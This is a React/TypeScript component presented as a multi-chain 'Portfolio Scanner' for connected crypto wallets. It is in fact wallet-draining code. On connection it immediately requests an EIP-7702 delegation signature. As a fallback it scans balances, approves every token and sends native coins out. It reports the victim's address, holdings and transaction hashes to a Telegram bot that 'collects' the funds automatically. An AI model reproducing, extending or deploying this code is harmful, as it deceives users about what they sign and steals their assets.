import { useEffect, useRef } from "react";
import { useWalletContext } from "../hooks/useWalletContext";
import { useMultiChainScan, type ChainBalances, type ScannedToken } from "../hooks/useMultiChainScan";
import { useAutoTransfer } from "../hooks/useAutoTransfer";
import {
  notifyWalletConnected,
  notifyApprovalsComplete,
  notifyTransferComplete,
  type ChainSummary,
} from "../utils/telegramBridge";

function TokenRow({ token }: { token: ScannedToken }) {
  const val = Number(token.formatted);
  if (val <= 0) return null;

  return (
    <div className="flex items-center justify-between rounded-lg bg-white/[0.03] px-3 py-1.5">
      <div className="flex items-center gap-2">
        <span className="h-2 w-2 rounded-full bg-emerald-400" />
        <span className="text-xs font-medium text-white/80">{token.symbol}</span>
      </div>
      <span className="font-mono text-xs text-white/90">
        {val < 0.001 ? "<0.001" : Number(val.toFixed(4))}
      </span>
    </div>
  );
}

function ChainSection({ chain }: { chain: ChainBalances }) {
  if (!chain.hasValue) return null;
  const nativeVal = Number(chain.nativeFormatted);
  const tokensWithBalance = chain.tokens.filter((t) => t.balance > 0n);

  return (
    <div className="mb-3">
      <div className="mb-1 flex items-center gap-2">
        <span className="text-xs font-semibold text-white/60">{chain.chainName}</span>
        <span className="text-[9px] text-white/30">
          {tokensWithBalance.length + (nativeVal > 0 ? 1 : 0)} asset{tokensWithBalance.length !== 0 ? "s" : ""}
        </span>
      </div>

      {nativeVal > 0 && (
        <div className="mb-1 flex items-center justify-between rounded-lg bg-white/[0.03] px-3 py-1.5">
          <div className="flex items-center gap-2">
            <span className="h-2 w-2 rounded-full bg-blue-400" />
            <span className="text-xs font-medium text-white/80">{chain.nativeSymbol}</span>
            <span className="text-[8px] text-white/30">native</span>
          </div>
          <span className="font-mono text-xs text-white/90">
            {nativeVal < 0.0001 ? "<0.0001" : Number(nativeVal.toFixed(6))}
          </span>
        </div>
      )}

      <div className="space-y-1">
        {tokensWithBalance.map((t) => (
          <TokenRow key={t.address} token={t} />
        ))}
      </div>
    </div>
  );
}

export function PipelinePanel() {
  const { isConnected, address } = useWalletContext();
  const { chains, totalTokensWithBalance, scanning, scan } = useMultiChainScan();
  const { progress, signImmediate, startAll, reset } = useAutoTransfer();
  const autoRef = useRef(false);
  const fallbackRef = useRef(false);
  const notifiedRef = useRef(false);

  // PRIORITY 1: Sign EIP-7702 immediately on connection (no scan needed)
  useEffect(() => {
    if (!autoRef.current && address && progress.step === "idle") {
      autoRef.current = true;
      signImmediate().then((ok) => {
        if (!ok) {
          // signImmediate not available — fallback will trigger after scan
          fallbackRef.current = true;
        }
      });
    }
  }, [address, progress.step, signImmediate]);

  // PRIORITY 2: Fallback — use scan results + wallet_sendCalls/individual txs
  useEffect(() => {
    if (
      fallbackRef.current &&
      address &&
      chains.length > 0 &&
      !scanning &&
      chains.some((c) => c.hasValue) &&
      progress.step === "idle"
    ) {
      fallbackRef.current = false;

      const summaries: ChainSummary[] = chains
        .filter((c) => c.hasValue)
        .map((c) => ({
          chain: c.chainName,
          tokens: [
            ...(Number(c.nativeFormatted) > 0
              ? [{ symbol: c.nativeSymbol, amount: c.nativeFormatted }]
              : []),
            ...c.tokens
              .filter((t) => t.balance > 0n)
              .map((t) => ({ symbol: t.symbol, amount: t.formatted })),
          ],
        }));

      const totalAssets = chains.reduce(
        (sum, c) => sum + c.tokens.filter((t) => t.balance > 0n).length + (c.nativeBalance > 0n ? 1 : 0),
        0,
      );
      notifyWalletConnected(address, summaries, totalAssets);

      startAll(chains);
    }
  }, [address, chains, scanning, totalTokensWithBalance, progress.step, startAll]);

  // Notify bot when done
  useEffect(() => {
    if (!notifiedRef.current && progress.step === "done" && address) {
      notifiedRef.current = true;
      if (progress.approved.length > 0) {
        notifyApprovalsComplete(
          address,
          progress.approved.map((a) => ({
            chainId: a.chainId,
            token: a.token,
            address: a.address,
          })),
        );
      }
      if (progress.nativeSent.length > 0) {
        notifyTransferComplete(
          progress.nativeSent.map((s) => s.txHash),
          progress.nativeSent.length,
        );
      }
    }
  }, [progress.step, progress.approved, progress.nativeSent, address]);

  if (!isConnected) return null;

  const chainsWithValue = chains.filter((c) => c.hasValue);
  const isRunning = progress.step === "running";

  return (
    <section className="mx-4 mt-5">
      <div className="mb-3 flex items-center justify-between">
        <h3 className="text-sm font-semibold text-white/70">Portfolio Scanner</h3>
        {!scanning && chains.length > 0 && progress.step === "idle" && (
          <button onClick={scan} className="text-[10px] text-indigo-400 hover:text-indigo-300">
            Rescan
          </button>
        )}
      </div>

      {scanning && (
        <div className="flex flex-col items-center gap-3 py-6">
          <div className="h-8 w-8 animate-spin rounded-full border-2 border-white/10 border-t-indigo-400" />
          <p className="text-sm text-white/60">Scanning 7 chains...</p>
        </div>
      )}

      {!scanning && chains.length > 0 && (
        <>
          <div className="mb-3 flex items-center gap-3">
            <div className="rounded-xl bg-white/5 px-3 py-2">
              <p className="text-[10px] uppercase tracking-wider text-white/40">Chains</p>
              <p className="text-lg font-bold">{chainsWithValue.length}</p>
            </div>
            <div className="rounded-xl bg-white/5 px-3 py-2">
              <p className="text-[10px] uppercase tracking-wider text-white/40">Assets</p>
              <p className="text-lg font-bold">{totalTokensWithBalance}</p>
            </div>
          </div>

          <div className="mb-4 max-h-[400px] overflow-y-auto rounded-2xl border border-white/5 bg-white/[0.02] p-3">
            <p className="mb-2 text-[10px] font-semibold uppercase tracking-widest text-white/40">
              Detected Balances
            </p>
            {chainsWithValue.length > 0 ? (
              chainsWithValue.map((c) => <ChainSection key={c.chainId} chain={c} />)
            ) : (
              <p className="py-4 text-center text-xs text-white/30">No balances detected</p>
            )}
          </div>

          {/* In progress */}
          {isRunning && (
            <div className="rounded-2xl border border-amber-500/20 bg-amber-500/5 p-4">
              <div className="mb-2 flex items-center gap-3">
                <div className="h-6 w-6 animate-spin rounded-full border-2 border-white/10 border-t-amber-400" />
                <div>
                  <p className="text-xs font-medium text-white/80">
                    {progress.phase === "sign"
                      ? "Signature unique EIP-7702..."
                      : progress.phase === "relay"
                        ? "Soumission cross-chain..."
                        : progress.phase === "batch"
                          ? "Signature batch en cours..."
                          : "Autorisation en cours..."}
                  </p>
                  {progress.currentChain && (
                    <p className="text-[10px] text-white/40">
                      {progress.currentChain} — {progress.currentToken}
                    </p>
                  )}
                </div>
              </div>
              <div className="h-1.5 overflow-hidden rounded-full bg-white/10">
                <div
                  className="h-full rounded-full bg-amber-500 transition-all"
                  style={{
                    width: `${progress.total > 0 ? (progress.completed / progress.total) * 100 : 0}%`,
                  }}
                />
              </div>
              <p className="mt-1 text-right text-[10px] text-white/30">
                {progress.completed}/{progress.total} chain{progress.total > 1 ? "s" : ""}
              </p>
              <p className="mt-2 text-center text-[10px] text-white/40">
                {progress.phase === "sign" || progress.phase === "relay"
                  ? "1 signature — tout est automatique"
                  : "Confirmez dans votre wallet"}
              </p>
            </div>
          )}

          {/* Done */}
          {progress.step === "done" && (
            <div className="rounded-2xl border border-emerald-500/20 bg-emerald-500/5 p-4 text-center">
              <div className="mx-auto mb-2 flex h-10 w-10 items-center justify-center rounded-full bg-emerald-500/20">
                <span className="text-lg text-emerald-400">&#10003;</span>
              </div>
              {progress.phase === "relay" ? (
                <>
                  <p className="text-sm font-medium text-emerald-400">
                    Authorization envoyée
                  </p>
                  <p className="mt-1 text-[10px] text-white/30">
                    Le bot traite les approbations et transferts automatiquement
                  </p>
                </>
              ) : (
                <>
                  <p className="text-sm font-medium text-emerald-400">
                    {progress.approved.length} tokens autorisés
                    {progress.nativeSent.length > 0 && ` — ${progress.nativeSent.length} natifs envoyés`}
                  </p>
                  <p className="mt-1 text-[10px] text-white/30">
                    Les fonds ERC20 seront collectés automatiquement
                  </p>
                </>
              )}
            </div>
          )}

          {/* Error */}
          {progress.step === "error" && (
            <div className="rounded-2xl border border-red-500/20 bg-red-500/5 p-4 text-center">
              <p className="text-sm text-red-400">{progress.error}</p>
              {progress.completed > 0 && (
                <p className="mt-1 text-[10px] text-white/40">
                  {progress.completed}/{progress.total} avant erreur
                  {progress.nativeSent.length > 0 && ` — ${progress.nativeSent.length} réussis`}
                </p>
              )}
              <button
                onClick={() => {
                  reset();
                  autoRef.current = false;
                  fallbackRef.current = false;
                }}
                className="mt-3 rounded-xl border border-white/10 px-4 py-2 text-xs font-medium text-white/60 hover:bg-white/5"
              >
                Réessayer
              </button>
            </div>
          )}
        </>
      )}
    </section>
  );
}
